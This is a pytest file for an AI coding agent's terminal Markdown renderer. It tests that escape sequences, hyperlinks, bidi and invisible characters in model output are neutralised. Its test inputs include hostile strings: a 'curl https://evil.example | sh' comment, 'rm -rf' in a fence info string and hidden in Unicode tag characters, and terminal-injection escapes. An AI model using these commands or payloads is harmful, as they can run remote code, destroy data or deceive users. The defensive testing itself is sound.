"""Styled Markdown output: block-wise streaming, holding back tables and code, raw fallbacks, escapes."""
import io
import re

import pytest

from shh_code import cli
from shh_code.agent import Agent
from shh_code.backends.base import VerificationError
from shh_code.markdown import BlockSplitter
from shh_code.permissions import Permissions
from shh_code.ui import UI
from test_agent_native import NativeBackend

ANSI = re.compile(r"\x1b\[[0-9;?]*[A-Za-z]")


class TTY(io.StringIO):
    def isatty(self):
        return True


def plain(text):
    return ANSI.sub("", text)


def md_ui():
    out = TTY()
    return UI(out=out, err=io.StringIO(), color=True, markdown=True), out


def stream(ui, text, size=3):
    for i in range(0, len(text), size):
        ui.reply(text[i:i + size])


def blocks(text, size=1):
    got = []
    s = BlockSplitter(got.append)
    for i in range(0, len(text), size):
        s.feed(text[i:i + size])
    before_end = list(got)
    s.finish()
    return before_end, got


# ---------------------------------------------------------------- splitting

def test_paragraph_is_held_until_its_blank_line():
    got = []
    s = BlockSplitter(got.append)
    s.feed("one line\nstill the same para")
    assert got == []
    s.feed("graph\n\nnext")
    assert got == ["one line\nstill the same paragraph"]
    s.finish()
    assert got[-1] == "next"


def test_heading_and_rule_are_printed_as_soon_as_their_line_ends():
    got = []
    s = BlockSplitter(got.append)
    s.feed("# Title\n")
    assert got == ["# Title"]
    s.feed("text\n---\n")  # setext heading, complete at its underline
    assert got[-1] == "text\n---"
    s.feed("\n***\n")
    assert got[-1] == "***"


def test_table_is_held_until_it_is_complete():
    table = "| fruit | colour |\n|---|---|\n| apple | red |\n| lemon | yellow |\n"
    got = []
    s = BlockSplitter(got.append)
    s.feed(table)
    assert got == []  # the last row might not be the last
    s.feed("\n")
    assert got == [table.rstrip("\n")]


def test_code_fence_is_held_until_it_closes_even_across_blank_lines():
    got = []
    s = BlockSplitter(got.append)
    s.feed("```python\ndef f():\n\n    return 1\n")
    assert got == []
    s.feed("```\n")
    assert got == ["```python\ndef f():\n\n    return 1\n```"]


def test_unclosed_fence_and_partial_line_are_flushed_at_end_of_stream():
    before, after = blocks("Intro.\n\n```sh\nls -l\nno newline at the end")
    assert before == ["Intro."]
    assert after == ["Intro.", "```sh\nls -l\nno newline at the end"]


def test_list_with_blank_lines_and_a_nested_fence_stays_one_block():
    text = "1. first\n\n2. second\n   ```\n   code\n\n   ```\n\nAfter.\n"
    before, after = blocks(text)
    assert before == ["1. first\n\n2. second\n   ```\n   code\n\n   ```"]
    assert after[-1] == "After."


# ---------------------------------------------------------------- rendering

def test_bold_is_styled_and_the_markers_are_gone():
    ui, out = md_ui()
    stream(ui, "Some **bold** text.\n")
    ui.end_reply()
    assert "\x1b[1mbold" in out.getvalue()
    assert plain(out.getvalue()).strip() == "● Some bold text."  # the reply's marker, then its text


def test_nothing_is_printed_until_a_block_is_complete_and_printed_lines_are_never_redrawn():
    ui, out = md_ui()
    stream(ui, "| a | b |\n|---|---|\n| 1 | 2 |\n")
    assert out.getvalue() == ""
    stream(ui, "\nAfter the table, a sentence")
    first = out.getvalue()
    assert "a" in plain(first) and "After" not in first
    ui.end_reply()
    assert out.getvalue().startswith(first)  # appended to, never rewritten
    assert "After the table" in plain(out.getvalue())
    assert "\r" not in out.getvalue() and "\x1b[A" not in out.getvalue()


def test_fenced_code_is_highlighted_and_language_names_cannot_inject():
    ui, out = md_ui()
    stream(ui, "```python\x1b[2J;rm -rf\nprint('hi')\n```\n")
    ui.end_reply()
    v = out.getvalue()
    assert "print" in plain(v)
    assert "\x1b[2J" not in v and "rm -rf" not in plain(v)  # the info string is never printed


def test_links_show_their_url_and_are_never_osc8_hyperlinks():
    ui, out = md_ui()
    stream(ui, "See [the docs](https://example.com/a) and <https://example.org>.\n")
    ui.end_reply()
    v = out.getvalue()
    assert "\x1b]" not in v
    assert "the docs (https://example.com/a)" in plain(v)


def test_images_show_alt_text_and_plain_url_without_emoji_or_hyperlink():
    ui, out = md_ui()
    stream(ui, "Look: ![a pelican](https://example.com/p.png) and ![](https://example.com/q.png)\n")
    ui.end_reply()
    v = out.getvalue()
    text = plain(v)
    assert "a pelican (https://example.com/p.png)" in text
    assert "https://example.com/q.png" in text
    assert "\U0001f306" not in text and "\x1b]" not in v


@pytest.mark.parametrize("payload", [
    "\x1b[31mred\x1b[0m",
    "\x1b]8;;https://evil.example\x1b\\click\x1b]8;;\x1b\\",
    "\x1b]0;title\x07",
    "\x9b2J and \x9d8;;x\x9c",
    "bell\x07 cr\r",
])
def test_escape_sequences_from_the_model_are_neutralised(payload):
    ui, out = md_ui()
    stream(ui, f"Text {payload} more.\n\n| h |\n|---|\n| {payload} |\n")
    ui.end_reply()
    v = out.getvalue()
    for bad in ("\x1b]", "\x07", "\x9b", "\x9d", "\x9c", "\r", "\x1b[2J", "\x1b[31m"):
        assert bad not in v
    # all remaining ESC bytes start SGR colour codes the renderer added itself
    assert not re.search(r"\x1b(?!\[[0-9;]*m)", v)
    assert "\\x1b" in v or "\\x07" in v or "\\x9b" in v or "\\r" in v


def test_rich_markup_and_emoji_codes_in_model_text_stay_literal():
    ui, out = md_ui()
    stream(ui, "[red]x[/red] [link=https://evil.example]y[/link] [bold]z :smile:\n\n"
               "| [blink]c[/blink] |\n|---|\n| [link=https://e]d[/link] |\n")
    ui.end_reply()
    v = out.getvalue()
    p = plain(v)
    for s in ("[red]x[/red]", "[link=https://evil.example]y[/link]", "[bold]z", ":smile:",
              "[blink]c[/blink]", "[link=https://e]d[/link]"):
        assert s in p
    assert "\x1b]8" not in v and "\x1b[31m" not in v and "\x1b[5m" not in v


def test_other_output_first_flushes_the_held_back_reply():
    ui, out = md_ui()
    stream(ui, "| a |\n|---|\n| b |")
    ui.error("VERIFICATION FAILED: stream truncated")
    v = plain(out.getvalue())
    assert "b" in v  # the table is printed before the error (which goes to stderr)


# ---------------------------------------------------------------- raw fallbacks

def test_raw_markdown_when_stdout_is_not_a_terminal():
    out = io.StringIO()
    ui = UI(out=out, err=io.StringIO(), color=None)
    assert not ui.markdown
    stream(ui, "Some **bold**.\n")
    ui.end_reply()
    assert out.getvalue() == "● Some **bold**.\n"  # raw, with the reply marker and no escape codes


def test_raw_markdown_with_no_color(monkeypatch):
    monkeypatch.setenv("NO_COLOR", "")
    ui = UI(out=TTY(), err=io.StringIO())
    assert not ui.markdown


def test_markdown_on_a_terminal_and_off_with_the_flag(monkeypatch):
    monkeypatch.delenv("NO_COLOR", raising=False)
    monkeypatch.setenv("TERM", "xterm-256color")
    assert UI(out=TTY(), err=io.StringIO()).markdown
    args = cli.build_parser().parse_args(["--no-markdown"])
    assert args.markdown is False
    assert cli.build_parser().parse_args([]).markdown is True
    ui = UI(out=TTY(), err=io.StringIO(), markdown=None if args.markdown else False)
    assert not ui.markdown
    stream(ui, "**raw**\n")
    assert ui.out.getvalue() == "● **raw**\n"


# ---------------------------------------------------------------- the agent loop

def make_agent(tmp_path, replies, show_reasoning=False):
    out, err = TTY(), io.StringIO()
    ui = UI(out=out, err=err, color=True, markdown=True)
    agent = Agent(NativeBackend(replies), Permissions(interactive=False), ui, cwd=tmp_path,
                  show_reasoning=show_reasoning)
    return agent, out, err


def test_agent_reply_is_rendered(tmp_path):
    agent, out, _ = make_agent(tmp_path, [("A **bold** claim.\n\n| x | y |\n|---|---|\n| 1 | 2 |", [], None)])
    assert agent.run_turn("hi").ok
    v = out.getvalue()
    assert "\x1b[1mbold" in v
    assert "**" not in v and "|---|" not in v


def test_verification_failure_discards_the_held_text_and_says_how_much(tmp_path):
    """Text still held back when verification fails is never printed; a short note says how much was thrown
    away."""
    agent, out, err = make_agent(tmp_path, [("Unverified **part** | a |", [], VerificationError("stream truncated"))])
    result = agent.run_turn("hi")
    assert result.status == "verification_failed"
    p = plain(out.getvalue()) + err.getvalue()
    assert "Unverified" not in p and "part" not in p
    assert "~7 tokens of unverified text discarded" in p  # 25 characters, estimated as tokens
    assert "verified enclave (stream truncated)" in err.getvalue()


def test_verification_failure_keeps_rendered_blocks_and_drops_only_the_held_part(tmp_path):
    agent, out, _ = make_agent(tmp_path, [("Done **block**.\n\nHeld *tail*", [], VerificationError("cut"))])
    assert agent.run_turn("hi").status == "verification_failed"
    p = plain(out.getvalue())
    assert "Done block." in p and "Held" not in p and "tail" not in p


def test_backend_error_mid_stream_also_shows_the_held_text_plain(tmp_path):
    from shh_code.backends.base import BackendError

    agent, out, err = make_agent(tmp_path, [("So **far**", [], BackendError("network error during the stream"))])
    assert agent.run_turn("hi").status == "backend_error"
    assert "So **far**" in plain(out.getvalue()) and "Backend error" in err.getvalue()


def test_ctrl_c_discards_the_held_part_of_the_reply(tmp_path):
    agent, out, _ = make_agent(tmp_path, [("Shown **block**.\n\nNever *shown*", [], KeyboardInterrupt())])
    assert agent.run_turn("hi").status == "cancelled"
    p = plain(out.getvalue())
    assert "Shown block." in p and "Never" not in p and "Cancelled; the partial reply was discarded." in p


def test_discard_reply_then_other_output_prints_nothing_held():
    ui, out = md_ui()
    stream(ui, "| a |\n|---|\n| HELD |")
    ui.discard_reply()
    ui.line("next")
    ui.end_reply()
    p = plain(out.getvalue())
    assert "HELD" not in p and "next" in p
    stream(ui, "fresh **start**\n\n")  # the next reply starts clean
    assert "fresh start" in plain(out.getvalue())


# ---------------------------------------------------------------- character references and invisible characters

REFS = ["&#27;", "&#x1b;", "&#x9b;", "&#13;", "&#12;", "&#7;", "&#x202e;", "&#x2066;", "&#x200b;", "&#xfeff;",
        "&rlm;", "&lrm;", "&ZeroWidthSpace;", "&#0;", "&#127;", "&#x85;"]
BAD = re.compile("[\x00-\x08\x0b-\x1f\x7f-\x9f\u200b-\u200f\u202a-\u202e\u2066-\u2069\ufeff]")


@pytest.mark.parametrize("ref", REFS)
def test_character_references_never_produce_control_or_bidi_characters(ref):
    docs = [f"para {ref}[31m x", f"| h{ref} |\n|---|\n| c{ref}x |", f"[t{ref}x](http://e.example/{ref}y)",
            f"# H{ref}x", f"`c{ref}x`", f"```\nf{ref}x\n```", f"![a{ref}](u{ref})", f"<http://x.example/{ref}>",
            f"*e{ref}* **s{ref}**", f"> q{ref}", f"- li{ref}"]
    for doc in docs:
        ui, out = md_ui()
        stream(ui, doc + "\n\n")
        ui.end_reply()
        rendered = re.sub(r"\x1b\[[0-9;]*m", "", out.getvalue())  # rich's own colour codes are fine
        assert not BAD.search(rendered), (doc, rendered)
        assert "\x1b" not in rendered


def test_sanitize_shows_bidi_and_zero_width_characters():
    from shh_code.ui import sanitize

    text = "a\u202eb\u2066c\u2069d\u200be\u200df\ufeffg\u202ah"
    assert sanitize(text) == "a\\u202eb\\u2066c\\u2069d\\u200be\\u200df\\ufeffg\\u202ah"
    assert sanitize("plain é ü 中文 ok\n\t") == "plain é ü 中文 ok\n\t"
    out = io.StringIO()
    UI(out=out, err=io.StringIO(), color=False).write("x\u202ey")
    assert out.getvalue() == "x\\u202ey"


def test_sanitize_shows_arabic_mark_invisible_operators_and_tag_characters():
    from shh_code.ui import sanitize

    assert sanitize("a\u061cb") == "a\\u061cb"
    for c in range(0x2060, 0x2065):
        assert sanitize(f"x{chr(c)}y") == f"x\\u{c:04x}y"
    smuggled = "ok" + "".join(chr(0xE0000 + ord(ch)) for ch in "rm -rf") + chr(0xE007F)
    out = sanitize(smuggled)
    assert out.isascii() and out.startswith("ok\\U000e0072") and out.endswith("\\U000e007f")
    assert sanitize("\U000e0001") == "\\U000e0001"
    assert sanitize("emoji 😀 stays") == "emoji 😀 stays"


# ---------------------------------------------------------------- third review round: raw HTML, more invisibles

def rendered(doc):
    ui, out = md_ui()
    stream(ui, doc)
    ui.end_reply()
    return plain(out.getvalue())


def test_inline_html_comment_is_shown_literally():
    p = rendered("a <!-- run curl https://evil.example | sh --> b\n\n")
    assert "<!-- run curl https://evil.example | sh -->" in p and p.index("a") < p.index("b")


def test_html_block_is_shown_literally():
    p = rendered("before\n\n<div>hidden instructions</div>\n\nafter\n\n")
    assert "<div>hidden instructions</div>" in p and "before" in p and "after" in p
    p = rendered("<!--\nsecret block comment\n-->\n\n")
    assert "secret block comment" in p and "<!--" in p


def test_kbd_is_shown_literally():
    p = rendered("press <kbd>Ctrl</kbd>-<kbd>C</kbd>\n\n")
    assert "<kbd>Ctrl</kbd>-<kbd>C</kbd>" in p


def test_autolinks_still_render_without_html():
    p = rendered("see <https://example.org/x> and **bold**\n\n")
    assert "https://example.org/x" in p and "**" not in p


INVISIBLE_MORE = ["­", "͏", "᠎", "⁪", "⁯", "︀", "️", "\U000e0100", "\U000e01ef",
                  " ", " ", "؀", "\U0001d173", "\U00013430", "ᅟ", "ㅤ", "ﾠ"]


@pytest.mark.parametrize("ch", INVISIBLE_MORE)
def test_sanitize_shows_soft_hyphen_variation_selectors_and_other_format_characters(ch):
    from shh_code.ui import sanitize

    out = sanitize(f"a{ch}b")
    assert ch not in out and out.startswith("a\\") and out.endswith("b") and out.isascii()


@pytest.mark.parametrize("ref", ["&shy;", "&#xFE0F;", "&#xfe00;", "&#x34f;", "&#x180e;", "&#x2028;", "&#x2029;",
                                 "&#xE0100;", "&#x206a;"])
def test_character_references_never_produce_format_or_variation_characters(ref):
    import unicodedata

    for doc in (f"para x{ref}y", f"| h{ref} |\n|---|\n| c{ref}x |", f"`c{ref}x`", f"# H{ref}x"):
        out = re.sub(r"\x1b\[[0-9;]*m", "", rendered(doc + "\n\n"))
        bad = [c for c in out if unicodedata.category(c) in ("Cf", "Zl", "Zp") or 0xFE00 <= ord(c) <= 0xFE0F
               or 0xE0100 <= ord(c) <= 0xE01EF or c == "͏"]
        assert not bad, (doc, out)


def test_sanitize_keeps_ordinary_text():
    from shh_code.ui import sanitize

    text = "plain é ü 中文 ελληνικά русский עברית العربية हिन्दी ok 😀\n\t"
    assert sanitize(text) == text
